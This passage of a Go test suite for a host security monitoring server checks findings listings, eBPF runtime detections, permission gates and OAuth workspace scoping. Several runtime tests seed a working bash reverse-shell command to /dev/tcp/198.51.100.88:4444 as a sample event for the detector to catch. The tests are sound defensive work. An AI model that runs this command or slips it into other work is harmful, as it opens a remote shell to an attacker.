			t.Errorf("recent change host = %+v", change)
		}
		kinds[change["kind"].(string)] = true
	}
	if !kinds["fim_modified"] || !kinds["fim_removed"] {
		t.Errorf("recent change kinds = %v", kinds)
	}

	result, text, isErr = callTool(t, s, token, "get_fim_status", map[string]any{"host_id": host.ID})
	if isErr {
		t.Fatalf("get_fim_status scoped error: %s", text)
	}
	if entries := asSlice(t, result["entries"]); len(entries) != len(wantStatuses) {
		t.Errorf("scoped entry count = %d, want %d", len(entries), len(wantStatuses))
	}

	result, text, isErr = callTool(t, s, token, "get_fim_status", map[string]any{"host_id": other.ID})
	if isErr {
		t.Fatalf("get_fim_status isolation error: %s", text)
	}
	if entries := asSlice(t, result["entries"]); len(entries) != 0 {
		t.Errorf("other workspace scoped entry count = %d, want 0", len(entries))
	}
}

func TestListFindingsFIMAndLogsCategories(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	host, _ := seedHost(t, st)
	ctx := context.Background()
	now := time.Now().UTC()

	if _, err := st.ReplaceHostFindings(ctx, models.DefaultWorkspaceID, host.ID, []models.Finding{
		{
			ID: "fnd_fim", Fingerprint: "fp-fim", RuleID: analyzer.RuleFIMCriticalFileChanged,
			Category: models.CategoryFIM, Severity: models.SeverityHigh, Status: models.FindingStatusOpen,
			Title: "Monitored file modified", Description: "sudoers changed", Remediation: "review",
		},
		{
			ID: "fnd_logs", Fingerprint: "fp-logs", RuleID: analyzer.RuleLogsSSHBruteforce,
			Category: models.CategoryLogs, Severity: models.SeverityHigh, Status: models.FindingStatusOpen,
			Title: "SSH brute-force burst", Description: "many failures", Remediation: "block",
		},
	}, now); err != nil {
		t.Fatalf("seed fim/logs findings: %v", err)
	}

	token := createKey(t, a, "read", auth.ScopeRead)
	for category, wantID := range map[string]string{"fim": "fnd_fim", "logs": "fnd_logs"} {
		result, text, isErr := callTool(t, s, token, "list_findings", map[string]any{"category": category})
		if isErr {
			t.Fatalf("list_findings %s error: %s", category, text)
		}
		findings := asSlice(t, result["findings"])
		if len(findings) != 1 {
			t.Fatalf("list_findings %s count = %d, want 1", category, len(findings))
		}
		finding := asMap(t, findings[0])
		if finding["id"] != wantID || finding["category"] != category {
			t.Errorf("list_findings %s = %+v", category, finding)
		}
	}
}

func seedRuntimeHost(t *testing.T, st store.Store, workspaceID, hostID, hostname, mode string) models.Host {
	t.Helper()
	ctx := context.Background()
	now := time.Now().UTC().Truncate(time.Second)

	host := models.Host{
		ID: hostID, WorkspaceID: workspaceID, Hostname: hostname, OS: "linux",
		Kernel: "6.8.0-45-generic", Status: models.HostStatusOnline, LastHeartbeatAt: now, CreatedAt: now,
	}
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("seed runtime host: %v", err)
	}
	sensor := &models.RuntimeSensorStatus{
		Enabled:        mode == models.RuntimeModeCoreEBPF,
		Active:         mode == models.RuntimeModeCoreEBPF,
		Mode:           mode,
		KernelVersion:  "6.8.0-45-generic",
		BTFAvailable:   true,
		ProbesAttached: []string{"sched/sched_process_exec"},
	}
	snap := models.Snapshot{
		ID: "snap_" + hostID, WorkspaceID: workspaceID, HostID: hostID, CollectedAt: now,
		Facts: models.SnapshotFacts{
			Host:          models.HostMetadata{Hostname: hostname, OS: "linux", Kernel: "6.8.0-45-generic"},
			RuntimeSensor: sensor,
		},
	}
	if err := st.CreateSnapshot(ctx, snap); err != nil {
		t.Fatalf("seed runtime snapshot: %v", err)
	}
	host.LatestSnapshotID = snap.ID
	host.LastSnapshotAt = &snap.CollectedAt
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("update runtime host: %v", err)
	}
	return host
}

func runtimeDetection(workspaceID, hostID, hostname, id string, kind, comm, exe, args string, at time.Time) models.RuntimeEvent {
	event := models.RuntimeEvent{
		ID: id, WorkspaceID: workspaceID, HostID: hostID, Hostname: hostname, Timestamp: at,
		Kind: kind, Comm: comm, Exe: exe, Args: args, PID: 100, PPID: 1, UID: 0,
	}
	ebpf.EvaluateEvent(&event)
	return event
}

func TestGetRuntimeSummary(t *testing.T) {
	t.Parallel()
	ls, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("open parquet log store: %v", err)
	}
	t.Cleanup(func() { _ = ls.Close() })

	s, st, a := newTestServerWithLogStore(t, ls)
	ctx := context.Background()
	now := time.Now().UTC().Truncate(time.Second)
	wid := models.DefaultWorkspaceID

	api := seedRuntimeHost(t, st, wid, "hst_runtime_api", "api-1", models.RuntimeModeCoreEBPF)
	db := seedRuntimeHost(t, st, wid, "hst_runtime_db", "db-1", models.RuntimeModeDisabled)
	cache := models.Host{
		ID: "hst_runtime_cache", WorkspaceID: wid, Hostname: "cache-2", OS: "linux",
		Kernel: "6.8.0-45-generic", Status: models.HostStatusOnline, LastHeartbeatAt: now, CreatedAt: now,
	}
	if err := st.UpsertHost(ctx, cache); err != nil {
		t.Fatalf("seed snapshotless runtime host: %v", err)
	}
	if err := st.EnsureWorkspace(ctx, models.Workspace{ID: "ws_other", Name: "Other", CreatedAt: now}); err != nil {
		t.Fatalf("seed other workspace: %v", err)
	}
	other := seedRuntimeHost(t, st, "ws_other", "hst_runtime_other", "other-1", models.RuntimeModeCoreEBPF)

	if _, err := st.ReplaceHostFindings(ctx, wid, api.ID, []models.Finding{{
		Fingerprint: "fp-runtime-reverse", RuleID: ebpf.RuleReverseShell,
		Category: models.CategoryRuntime, Severity: models.SeverityCritical,
		Status: models.FindingStatusOpen, Title: "Interactive reverse shell detected",
	}}, now); err != nil {
		t.Fatalf("seed runtime finding: %v", err)
	}

	reverse := runtimeDetection(wid, api.ID, api.Hostname, "rt_reverse", models.RuntimeKindExec,
		"bash", "/usr/bin/bash", "bash -i >& /dev/tcp/198.51.100.88/4444 0>&1", now.Add(-time.Minute))
	reverse.ContainerID = "a4c8e12f9b01"
	outbound := runtimeDetection(wid, db.ID, db.Hostname, "rt_outbound", models.RuntimeKindNetConnect,
		"postgres", "/usr/lib/postgresql/15/bin/postgres", "", now.Add(-2*time.Minute))
	outbound.DestIP = "185.220.101.47"
	outbound.DestPort = 8443
	ebpf.EvaluateEvent(&outbound)
	benign := models.RuntimeEvent{
		ID: "rt_benign", WorkspaceID: wid, HostID: db.ID, Hostname: db.Hostname, Timestamp: now.Add(-3 * time.Minute),
		Kind: models.RuntimeKindExec, Comm: "worker", Exe: "/usr/local/bin/worker", Severity: models.SeverityInfo,
	}
	otherEvent := runtimeDetection("ws_other", other.ID, other.Hostname, "rt_other", models.RuntimeKindExec,
		"bash", "/usr/bin/bash", "bash -i >& /dev/tcp/198.51.100.90/4444 0>&1", now.Add(-time.Minute))

	events := make([]models.SecurityLogEvent, 0, 3)
	for _, event := range []models.RuntimeEvent{reverse, outbound, benign} {
		events = append(events, ebpf.EventToLogEvent(event))
	}
	if err := ls.Append(ctx, wid, events); err != nil {
		t.Fatalf("append runtime events: %v", err)
	}
	if err := ls.Append(ctx, "ws_other", []models.SecurityLogEvent{ebpf.EventToLogEvent(otherEvent)}); err != nil {
		t.Fatalf("append other runtime events: %v", err)
	}

	token := createKey(t, a, "read", auth.ScopeRead)
	result, text, isErr := callTool(t, s, token, "get_runtime_summary", map[string]any{})
	if isErr {
		t.Fatalf("get_runtime_summary error: %s", text)
	}
	if result["total_hosts"] != float64(3) || result["active_sensors"] != float64(1) {
		t.Errorf("summary coverage = total %v active %v, want 3/1", result["total_hosts"], result["active_sensors"])
	}
	if result["log_driver"] != logstore.DriverParquet {
		t.Errorf("summary log_driver = %v", result["log_driver"])
	}
	if result["total_events"] != float64(3) {
		t.Errorf("summary total_events = %v, want 3", result["total_events"])
	}
	counts := asMap(t, result["severity_counts"])
	if counts["critical"] != float64(1) || counts["high"] != float64(1) || counts["info"] != float64(0) {
		t.Errorf("severity_counts = %+v", counts)
	}

	mitre := asSlice(t, result["mitre_breakdown"])
	if len(mitre) != 2 {
		t.Fatalf("mitre_breakdown = %d, want 2", len(mitre))
	}
	techniques := map[string]bool{}
	for _, raw := range mitre {
		entry := asMap(t, raw)
		techniques[entry["technique"].(string)] = true
	}
	if !techniques["T1059.004"] || !techniques["T1071"] {
		t.Errorf("mitre techniques = %v", techniques)
	}

	hosts := asSlice(t, result["hosts"])
	if len(hosts) != 3 {
		t.Fatalf("summary hosts = %d, want 3", len(hosts))
	}
	if asMap(t, hosts[0])["host_id"] != api.ID {
		t.Errorf("hosts not active-first: %+v", hosts)
	}
	byID := map[string]map[string]any{}
	for _, raw := range hosts {
		row := asMap(t, raw)
		byID[row["host_id"].(string)] = row
	}
	if row := byID[api.ID]; row["open_detections"] != float64(1) || asMap(t, row["sensor"])["mode"] != models.RuntimeModeCoreEBPF {
		t.Errorf("api host summary = %+v", row)
	}
	if row := byID[db.ID]; row["open_detections"] != float64(0) || asMap(t, row["sensor"])["mode"] != models.RuntimeModeDisabled {
		t.Errorf("db host summary = %+v", row)
	}
	if row := byID[cache.ID]; asMap(t, row["sensor"])["mode"] != models.RuntimeModeDisabled ||
		asMap(t, row["sensor"])["kernel_version"] != "6.8.0-45-generic" {
		t.Errorf("snapshotless host summary = %+v", row)
	}

	recent := asSlice(t, result["recent_detections"])
	if len(recent) != 2 {
		t.Fatalf("recent_detections = %d, want 2", len(recent))
	}
	if asMap(t, recent[0])["rule_id"] != ebpf.RuleReverseShell {
		t.Errorf("newest detection = %+v", recent[0])
	}

	result, text, isErr = callTool(t, s, token, "get_runtime_summary", map[string]any{"host_id": api.ID})
	if isErr {
		t.Fatalf("get_runtime_summary host error: %s", text)
	}
	if result["total_hosts"] != float64(1) || result["total_events"] != float64(1) || result["active_sensors"] != float64(1) {
		t.Errorf("scoped summary = total %v events %v active %v", result["total_hosts"], result["total_events"], result["active_sensors"])
	}
}

func TestQueryRuntimeEvents(t *testing.T) {
	t.Parallel()
	ls, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("open parquet log store: %v", err)
	}
	t.Cleanup(func() { _ = ls.Close() })

	s, st, a := newTestServerWithLogStore(t, ls)
	ctx := context.Background()
	now := time.Now().UTC().Truncate(time.Second)
	wid := models.DefaultWorkspaceID

	api := seedRuntimeHost(t, st, wid, "hst_runtime_api", "api-1", models.RuntimeModeCoreEBPF)
	db := seedRuntimeHost(t, st, wid, "hst_runtime_db", "db-1", models.RuntimeModeCoreEBPF)
	if err := st.EnsureWorkspace(ctx, models.Workspace{ID: "ws_other", Name: "Other", CreatedAt: now}); err != nil {
		t.Fatalf("seed other workspace: %v", err)
	}
	other := seedRuntimeHost(t, st, "ws_other", "hst_runtime_other", "other-1", models.RuntimeModeCoreEBPF)

	reverse := runtimeDetection(wid, api.ID, api.Hostname, "rt_reverse", models.RuntimeKindExec,
		"bash", "/usr/bin/bash", "bash -i >& /dev/tcp/198.51.100.88/4444 0>&1", now.Add(-time.Minute))
	outbound := runtimeDetection(wid, db.ID, db.Hostname, "rt_outbound", models.RuntimeKindNetConnect,
		"postgres", "/usr/lib/postgresql/15/bin/postgres", "", now.Add(-2*time.Minute))
	outbound.DestIP = "185.220.101.47"
	outbound.DestPort = 8443
	ebpf.EvaluateEvent(&outbound)
	benign := models.RuntimeEvent{
		ID: "rt_benign", WorkspaceID: wid, HostID: db.ID, Hostname: db.Hostname, Timestamp: now.Add(-10 * time.Minute),
		Kind: models.RuntimeKindExec, Comm: "worker", Exe: "/usr/local/bin/worker", Severity: models.SeverityInfo,
	}
	otherEvent := runtimeDetection("ws_other", other.ID, other.Hostname, "rt_other", models.RuntimeKindExec,
		"bash", "/usr/bin/bash", "bash -i >& /dev/tcp/198.51.100.90/4444 0>&1", now.Add(-time.Minute))

	events := make([]models.SecurityLogEvent, 0, 3)
	for _, event := range []models.RuntimeEvent{reverse, outbound, benign} {
		events = append(events, ebpf.EventToLogEvent(event))
	}
	if err := ls.Append(ctx, wid, events); err != nil {
		t.Fatalf("append runtime events: %v", err)
	}
	if err := ls.Append(ctx, "ws_other", []models.SecurityLogEvent{ebpf.EventToLogEvent(otherEvent)}); err != nil {
		t.Fatalf("append other runtime events: %v", err)
	}

	token := createKey(t, a, "read", auth.ScopeRead)
	result, text, isErr := callTool(t, s, token, "query_runtime_events", map[string]any{})
	if isErr {
		t.Fatalf("query_runtime_events error: %s", text)
	}
	if result["total"] != float64(3) || len(asSlice(t, result["events"])) != 3 {
		t.Errorf("all events total = %v count = %d, want 3", result["total"], len(asSlice(t, result["events"])))
	}

	for _, tc := range []struct {
		name string
		args map[string]any
		want int
	}{
		{"kind", map[string]any{"kind": "exec"}, 2},
		{"severity", map[string]any{"severity": "critical"}, 1},
		{"host", map[string]any{"host_id": api.ID}, 1},
		{"rule", map[string]any{"rule_id": ebpf.RuleReverseShell}, 1},
		{"query", map[string]any{"query": "T1059.004"}, 1},
		{"since", map[string]any{"since": "5m"}, 2},
		{"limit", map[string]any{"limit": 1}, 1},
	} {
		result, text, isErr = callTool(t, s, token, "query_runtime_events", tc.args)
		if isErr {
			t.Fatalf("query_runtime_events %s error: %s", tc.name, text)
		}
		if got := len(asSlice(t, result["events"])); got != tc.want {
			t.Errorf("query_runtime_events %s count = %d, want %d", tc.name, got, tc.want)
		}
	}

	result, text, isErr = callTool(t, s, token, "query_runtime_events", map[string]any{"rule_id": ebpf.RuleReverseShell})
	if isErr {
		t.Fatalf("query_runtime_events rule error: %s", text)
	}
	if result["total"] != float64(1) {
		t.Errorf("rule-filtered total = %v, want 1", result["total"])
	}
	if event := asMap(t, asSlice(t, result["events"])[0]); event["mitre_technique"] != "T1059.004" {
		t.Errorf("rule-filtered event = %+v", event)
	}

	for _, invalid := range []struct {
		args map[string]any
		want string
	}{
		{map[string]any{"severity": "bogus"}, "invalid severity"},
		{map[string]any{"since": "bogus"}, "invalid since"},
	} {
		if _, text, isErr = callTool(t, s, token, "query_runtime_events", invalid.args); !isErr || !strings.Contains(text, invalid.want) {
			t.Errorf("query_runtime_events %v error = %q isError = %v", invalid.args, text, isErr)
		}
	}

	noStore, _, noStoreAuth := newTestServer(t)
	noStoreToken := createKey(t, noStoreAuth, "read", auth.ScopeRead)
	result, text, isErr = callTool(t, noStore, noStoreToken, "query_runtime_events", map[string]any{})
	if isErr {
		t.Fatalf("query_runtime_events without store error: %s", text)
	}
	if events := asSlice(t, result["events"]); len(events) != 0 {
		t.Errorf("no-store runtime events = %d, want 0", len(events))
	}
	if result["total"] != float64(0) {
		t.Errorf("no-store runtime total = %v, want 0", result["total"])
	}
	if stats := asMap(t, result["stats"]); stats["driver"] != "none" {
		t.Errorf("no-store runtime driver = %v, want none", stats["driver"])
	}

	result, text, isErr = callTool(t, noStore, noStoreToken, "get_runtime_summary", map[string]any{})
	if isErr {
		t.Fatalf("get_runtime_summary without store error: %s", text)
	}
	if result["log_driver"] != "none" || result["total_events"] != float64(0) {
		t.Errorf("no-store runtime summary = %+v", result)
	}
}

func TestQueryRuntimeEventsRuleBeyondRecentLimit(t *testing.T) {
	t.Parallel()
	ls, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("open parquet log store: %v", err)
	}
	t.Cleanup(func() { _ = ls.Close() })

	s, st, a := newTestServerWithLogStore(t, ls)
	ctx := context.Background()
	now := time.Now().UTC().Truncate(time.Second)
	wid := models.DefaultWorkspaceID
	host := seedRuntimeHost(t, st, wid, "hst_runtime_bulk", "bulk-1", models.RuntimeModeCoreEBPF)

	reverse := runtimeDetection(wid, host.ID, host.Hostname, "rt_reverse_old", models.RuntimeKindExec,
		"bash", "/usr/bin/bash", "bash -i >& /dev/tcp/198.51.100.88/4444 0>&1", now.Add(-time.Hour))
	events := []models.SecurityLogEvent{ebpf.EventToLogEvent(reverse)}
	for i := 0; i < 520; i++ {
		benign := models.RuntimeEvent{
			ID:          fmt.Sprintf("rt_bulk_%03d", i),
			WorkspaceID: wid, HostID: host.ID, Hostname: host.Hostname,
			Timestamp: now.Add(-time.Duration(i) * time.Second),
			Kind:      models.RuntimeKindExec, Comm: "worker", Exe: "/usr/local/bin/worker",
			Severity: models.SeverityInfo,
		}
		events = append(events, ebpf.EventToLogEvent(benign))
	}
	if err := ls.Append(ctx, wid, events); err != nil {
		t.Fatalf("append runtime events: %v", err)
	}

	token := createKey(t, a, "read", auth.ScopeRead)
	result, text, isErr := callTool(t, s, token, "query_runtime_events", map[string]any{
		"rule_id": ebpf.RuleReverseShell,
		"limit":   1,
	})
	if isErr {
		t.Fatalf("query_runtime_events rule error: %s", text)
	}
	if result["total"] != float64(1) {
		t.Errorf("rule-filtered total = %v, want 1", result["total"])
	}
	found := asSlice(t, result["events"])
	if len(found) != 1 || asMap(t, found[0])["rule_id"] != ebpf.RuleReverseShell {
		t.Errorf("rule-filtered events = %+v", found)
	}
}

func TestListFindingsRuntimeCategory(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	host, _ := seedHost(t, st)
	ctx := context.Background()
	now := time.Now().UTC()

	if _, err := st.ReplaceHostFindings(ctx, models.DefaultWorkspaceID, host.ID, []models.Finding{{
		ID: "fnd_runtime", Fingerprint: "fp-runtime", RuleID: ebpf.RuleReverseShell,
		Category: models.CategoryRuntime, Severity: models.SeverityCritical, Status: models.FindingStatusOpen,
		Title: "Interactive reverse shell detected", Description: "reverse shell", Remediation: "isolate host",
	}}, now); err != nil {
		t.Fatalf("seed runtime finding: %v", err)
	}

	token := createKey(t, a, "read", auth.ScopeRead)
	result, text, isErr := callTool(t, s, token, "list_findings", map[string]any{"category": "runtime"})
	if isErr {
		t.Fatalf("list_findings runtime error: %s", text)
	}
	findings := asSlice(t, result["findings"])
	if len(findings) != 1 {
		t.Fatalf("runtime findings = %d, want 1", len(findings))
	}
	finding := asMap(t, findings[0])
	if finding["id"] != "fnd_runtime" || finding["category"] != string(models.CategoryRuntime) {
		t.Errorf("runtime finding = %+v", finding)
	}
	if controls := asStrings(t, finding["controls"]); !containsValue(controls, "SI-4") {
		t.Errorf("runtime finding controls = %v, want SI-4", controls)
	}
}

func createWorkspaceUser(t *testing.T, st store.Store, userID, workspaceID, email, roleName string) {
	t.Helper()
	ctx := context.Background()
	if err := st.CreateUser(ctx, models.User{ID: userID, WorkspaceID: workspaceID, Email: email, Role: roleName}); err != nil {
		t.Fatalf("create user %s: %v", userID, err)
	}
}

func addWorkspaceMember(t *testing.T, st store.Store, workspaceID, userID, roleName string) {
	t.Helper()
	ctx := context.Background()
	role, err := st.GetWorkspaceRoleByName(ctx, workspaceID, roleName)
	if err != nil {
		t.Fatalf("get role %s in %s: %v", roleName, workspaceID, err)
	}
	if err := st.UpsertWorkspaceMember(ctx, workspaceID, userID, role.ID); err != nil {
		t.Fatalf("add member %s to %s: %v", userID, workspaceID, err)
	}
}

func createOAuthToken(t *testing.T, st store.Store, a *auth.LocalAdminAuth, userID, workspaceID string, perms []string) string {
	t.Helper()
	raw, hash, _, err := a.GenerateToken("vfo")
	if err != nil {
		t.Fatalf("generate oauth token: %v", err)
	}
	now := time.Now().UTC()
	if err := st.CreateOAuthToken(context.Background(), models.OAuthToken{
		TokenHash:   hash,
		UserID:      userID,
		WorkspaceID: workspaceID,
		Scope:       auth.ScopeRead,
		Permissions: perms,
		ExpiresAt:   now.Add(time.Hour),
		CreatedAt:   now,
	}); err != nil {
		t.Fatalf("create oauth token: %v", err)
	}
	return raw
}

func TestUnauthenticatedRequestsAdvertiseOAuthDiscovery(t *testing.T) {
	t.Parallel()
	s, _, _ := newTestServer(t)
	want := `Bearer resource_metadata="https://vulnfrog.test/.well-known/oauth-protected-resource"`

	for _, tc := range []struct {
		method string
		body   []byte
	}{
		{http.MethodPost, []byte(`{"jsonrpc":"2.0","id":1,"method":"initialize"}`)},
		{http.MethodGet, nil},
	} {
		rec := do(t, s, tc.method, "", tc.body)
		if rec.Code != http.StatusUnauthorized {
			t.Errorf("%s status = %d, want %d", tc.method, rec.Code, http.StatusUnauthorized)
		}
		if got := rec.Header().Get("WWW-Authenticate"); got != want {
			t.Errorf("%s WWW-Authenticate = %q, want %q", tc.method, got, want)
		}
	}
}

func TestGranularAPIKeyPermissions(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	host, _ := seedHost(t, st)
	token := createKey(t, a, "hosts-reader", models.PermHostsRead)

	result, text, isErr := callTool(t, s, token, "list_hosts", map[string]any{})
	if isErr {
		t.Fatalf("list_hosts error: %s", text)
	}
	hosts := asSlice(t, result["hosts"])
	if len(hosts) != 1 || asMap(t, hosts[0])["id"] != host.ID {
		t.Errorf("list_hosts = %+v", hosts)
	}

	for _, tc := range []struct {
		tool string
		want string
	}{
		{"list_findings", "forbidden: missing permission findings:read"},
		{"export_poam", "forbidden: missing permission compliance:export"},
		{"list_roles", "forbidden: missing permission members:read"},
	} {
		_, text, isErr = callTool(t, s, token, tc.tool, map[string]any{})
		if !isErr || text != tc.want {
			t.Errorf("%s error = %q isError = %v, want %q", tc.tool, text, isErr, tc.want)
		}
	}
}

func TestEveryPermissionGatedToolRequiresItsPermission(t *testing.T) {
	t.Parallel()
	s, _, a := newTestServer(t)
	token := createKey(t, a, "workspace-admin", models.PermWorkspaceManage)

	cases := []struct {
		tool string
		perm string
	}{
		{"list_hosts", models.PermHostsRead},
		{"get_host_detail", models.PermHostsRead},
		{"get_attack_surface", models.PermHostsRead},
		{"get_attack_paths", models.PermFindingsRead},
		{"explain_host_risk", models.PermHostsRead},
		{"list_findings", models.PermFindingsRead},
		{"search_inventory", models.PermHostsRead},
		{"assess_cve", models.PermFindingsRead},
		{"get_host_drift", models.PermHostsRead},
		{"create_enrollment_token", models.PermHostsEnroll},
		{"get_agent_install_command", models.PermHostsEnroll},
		{"set_host_tags", models.PermHostsEnroll},
		{"get_fleet_overview", models.PermHostsRead},
		{"suppress_finding", models.PermFindingsSuppress},
		{"unsuppress_finding", models.PermFindingsSuppress},
		{"list_alert_channels", models.PermAlertsRead},
		{"upsert_alert_channel", models.PermAlertsWrite},
		{"get_policy", models.PermComplianceRead},
		{"update_policy", models.PermCompliancePolicy},
		{"get_compliance_summary", models.PermComplianceRead},
		{"export_poam", models.PermComplianceExport},
		{"query_security_logs", models.PermLogsRead},
		{"query_audit_log", models.PermLogsRead},
		{"verify_audit_log", models.PermLogsRead},
		{"get_fim_status", models.PermFIMRead},
		{"get_runtime_summary", models.PermRuntimeRead},
		{"query_runtime_events", models.PermRuntimeRead},
		{"list_roles", models.PermMembersRead},
		{"list_members", models.PermMembersRead},
		{"list_pending_pairings", models.PermHostsEnroll},
		{"approve_pairing", models.PermHostsEnroll},
		{"reject_pairing", models.PermHostsEnroll},
		{"list_wakeups", models.PermAlertsRead},
		{"upsert_wakeup", models.PermAlertsWrite},
		{"delete_wakeup", models.PermAlertsWrite},
		{"test_wakeup", models.PermAlertsWrite},
	}
	if len(cases) != 36 {
		t.Fatalf("permission-gated tool count = %d, want 36", len(cases))
	}
	for _, tc := range cases {
		_, text, isErr := callTool(t, s, token, tc.tool, map[string]any{})
		want := fmt.Sprintf("forbidden: missing permission %s", tc.perm)
		if !isErr || text != want {
			t.Errorf("%s error = %q isError = %v, want %q", tc.tool, text, isErr, want)
		}
	}
}

func TestOAuthTokenAccessAndWorkspaceTools(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	seedHost(t, st)
	createWorkspaceUser(t, st, "usr_oauth", models.DefaultWorkspaceID, "oauth@example.com", models.SystemRoleViewer)
	addWorkspaceMember(t, st, models.DefaultWorkspaceID, "usr_oauth", models.SystemRoleViewer)
	token := createOAuthToken(t, st, a, "usr_oauth", models.DefaultWorkspaceID, models.PermissionsForScopes([]string{auth.ScopeRead}))

	if rec := rpc(t, s, token, "initialize", nil); rec.Code != http.StatusOK {
		t.Fatalf("initialize status = %d, body %s", rec.Code, rec.Body.String())
	}

	result, text, isErr := callTool(t, s, token, "list_hosts", map[string]any{})
	if isErr {
		t.Fatalf("list_hosts error: %s", text)
	}
	if hosts := asSlice(t, result["hosts"]); len(hosts) != 1 {
		t.Errorf("list_hosts count = %d, want 1", len(hosts))
	}

	result, text, isErr = callTool(t, s, token, "list_workspaces", map[string]any{})
	if isErr {
		t.Fatalf("list_workspaces error: %s", text)
	}
	workspaces := asSlice(t, result["workspaces"])
	if len(workspaces) != 1 {
		t.Fatalf("list_workspaces count = %d, want 1", len(workspaces))
	}
	ws := asMap(t, workspaces[0])
	if ws["id"] != models.DefaultWorkspaceID || ws["role_name"] != models.SystemRoleViewer || ws["host_count"] != float64(1) {
		t.Errorf("workspace summary = %+v", ws)
	}

	result, text, isErr = callTool(t, s, token, "list_roles", map[string]any{})
	if isErr {
		t.Fatalf("list_roles error: %s", text)
	}
	roles := asSlice(t, result["roles"])
	if len(roles) != 4 {
		t.Fatalf("list_roles count = %d, want 4", len(roles))
	}
	var viewerPermissions []string
	for _, raw := range roles {
		role := asMap(t, raw)
		if role["name"] == models.SystemRoleViewer {
			viewerPermissions = asStrings(t, role["permissions"])
		}
	}
	if !containsValue(viewerPermissions, models.PermMembersRead) {
		t.Errorf("viewer permissions = %v, want %s", viewerPermissions, models.PermMembersRead)
	}

	result, text, isErr = callTool(t, s, token, "list_members", map[string]any{})
	if isErr {
		t.Fatalf("list_members error: %s", text)
	}
	members := asSlice(t, result["members"])
	if len(members) != 1 {
		t.Fatalf("list_members count = %d, want 1", len(members))
	}
	if member := asMap(t, members[0]); member["user_id"] != "usr_oauth" || member["role_name"] != models.SystemRoleViewer {
		t.Errorf("member = %+v", member)
	}
}

func TestMultiWorkspaceOAuthTokenSwitching(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
	now := time.Now().UTC()
	seedHost(t, st)
	if err := st.EnsureWorkspace(ctx, models.Workspace{ID: "ws_other", Name: "Other", CreatedAt: now}); err != nil {
		t.Fatalf("seed other workspace: %v", err)
	}
	if err := st.UpsertHost(ctx, models.Host{
		ID: "hst_other", WorkspaceID: "ws_other", Hostname: "other-1", Status: models.HostStatusOnline, CreatedAt: now,
	}); err != nil {
		t.Fatalf("seed other host: %v", err)
	}

	createWorkspaceUser(t, st, "usr_multi", models.DefaultWorkspaceID, "multi@example.com", models.SystemRoleMember)
	addWorkspaceMember(t, st, models.DefaultWorkspaceID, "usr_multi", models.SystemRoleMember)
	addWorkspaceMember(t, st, "ws_other", "usr_multi", models.SystemRoleViewer)
	token := createOAuthToken(t, st, a, "usr_multi", "", models.AllPermissions())

	result, text, isErr := callTool(t, s, token, "list_workspaces", map[string]any{})
	if isErr {
		t.Fatalf("list_workspaces error: %s", text)
	}
	workspaces := asSlice(t, result["workspaces"])
	if len(workspaces) != 2 {
		t.Fatalf("list_workspaces count = %d, want 2", len(workspaces))
	}
	for _, raw := range workspaces {
		if asMap(t, raw)["host_count"] != float64(1) {
			t.Errorf("workspace host_count = %+v", raw)
		}
	}

	result, text, isErr = callTool(t, s, token, "list_hosts", map[string]any{})
	if isErr {
		t.Fatalf("list_hosts default error: %s", text)
	}
	if hosts := asSlice(t, result["hosts"]); len(hosts) != 1 || asMap(t, hosts[0])["id"] != "hst_test" {
		t.Errorf("default hosts = %+v", hosts)
	}

	result, text, isErr = callTool(t, s, token, "list_hosts", map[string]any{"workspace": "Other"})
	if isErr {
		t.Fatalf("list_hosts other error: %s", text)
	}
	if hosts := asSlice(t, result["hosts"]); len(hosts) != 1 || asMap(t, hosts[0])["id"] != "hst_other" {
		t.Errorf("other workspace hosts = %+v", hosts)
	}

	_, text, isErr = callTool(t, s, token, "suppress_finding", map[string]any{
		"workspace":   models.DefaultWorkspaceID,
		"fingerprint": "fp-multi",
		"reason":      "member can suppress",
	})
	if isErr {
		t.Fatalf("suppress_finding as member error: %s", text)
	}

	_, text, isErr = callTool(t, s, token, "suppress_finding", map[string]any{
		"workspace":   "ws_other",
		"fingerprint": "fp-multi",
		"reason":      "viewer cannot suppress",
	})
	if !isErr || text != "forbidden: missing permission findings:suppress" {
		t.Errorf("suppress_finding as viewer error = %q isError = %v", text, isErr)
	}

	_, text, isErr = callTool(t, s, token, "list_hosts", map[string]any{"workspace": "ws_missing"})
	if !isErr || text != "forbidden: unauthorized workspace" {
		t.Errorf("unauthorized workspace error = %q isError = %v", text, isErr)
	}

	pinnedKey := createKey(t, a, "pinned", models.PermHostsRead)
	_, text, isErr = callTool(t, s, pinnedKey, "list_hosts", map[string]any{"workspace": "ws_other"})
	if !isErr || text != "forbidden: unauthorized workspace" {
		t.Errorf("pinned api key cross-workspace error = %q isError = %v", text, isErr)
	}

	headerReq := httptest.NewRequest(http.MethodPost, "/mcp", bytes.NewReader([]byte(`{"jsonrpc":"2.0","id":1,"method":"tools/list"}`)))
	headerReq.Header.Set("Authorization", "Bearer "+pinnedKey)
	headerReq.Header.Set("X-Workspace-ID", "ws_other")
	headerRec := httptest.NewRecorder()
	s.ServeHTTP(headerRec, headerReq)
	if headerRec.Code != http.StatusForbidden {
		t.Errorf("X-Workspace-ID status = %d, want %d", headerRec.Code, http.StatusForbidden)
	}

	pinnedToken := createOAuthToken(t, st, a, "usr_multi", models.DefaultWorkspaceID, models.AllPermissions())
	result, text, isErr = callTool(t, s, pinnedToken, "list_hosts", map[string]any{})
	if isErr {
		t.Fatalf("pinned oauth list_hosts error: %s", text)
	}
	if hosts := asSlice(t, result["hosts"]); len(hosts) != 1 || asMap(t, hosts[0])["id"] != "hst_test" {
		t.Errorf("pinned oauth hosts = %+v", hosts)
	}
	_, text, isErr = callTool(t, s, pinnedToken, "list_hosts", map[string]any{"workspace": "ws_other"})
	if !isErr || text != "forbidden: unauthorized workspace" {
		t.Errorf("pinned oauth cross-workspace error = %q isError = %v", text, isErr)
	}
}

func TestPagerDutyAlertChannelMasking(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	ctx := context.Background()
